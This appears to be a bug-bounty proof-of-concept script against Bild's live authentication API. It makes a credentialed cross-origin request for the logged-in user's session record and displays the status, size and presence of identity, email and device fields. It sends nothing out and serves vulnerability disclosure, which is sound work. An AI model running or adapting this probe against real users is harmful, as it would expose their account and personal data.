/* Authorised bug bounty PoC (Axel Springer National Media & Tech, Intigriti).
   Reads ONLY the researcher's own session record. Nothing is sent to any third party:
   the script counts bytes and checks for field NAMES, it never transmits the body. */
(function () {
  function out(s) {
    var d = document.getElementById('zq9box');
    if (!d) {
      d = document.createElement('div'); d.id = 'zq9box';
      d.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#002b5c;' +
        'color:#fff;font:bold 21px/1.4 Arial,Helvetica,sans-serif;padding:16px 20px;white-space:pre-wrap';
      (document.body || document.documentElement).appendChild(d);
    }
    d.textContent = s;
  }
  var O = 'zq9mark origin=' + document.domain;
  out(O + '\nfetch pending');
  fetch('https://consumer-api.prod.auth.bild.de/sessions/whoami', { credentials: 'include' })
    .then(function (r) { return r.text().then(function (t) { return [r.status, t]; }); })
    .then(function (a) {
      var mark = 'zq9mark_' + a[1].length;
      try { top.document.title = mark; } catch (e) { }
      document.title = mark;
      out(O + '\nstatus=' + a[0] + ' bytes=' + a[1].length +
        '\nidentity=' + (a[1].indexOf('"identity"') > -1) +
        ' email_field=' + (a[1].indexOf('"email"') > -1) +
        ' devices=' + (a[1].indexOf('"devices"') > -1));
    })
    .catch(function (e) {
      try { top.document.title = 'zq9mark_refused'; } catch (_) { }
      document.title = 'zq9mark_refused';
      out(O + '\nfetch REFUSED by the browser\n' + e);
    });
})();
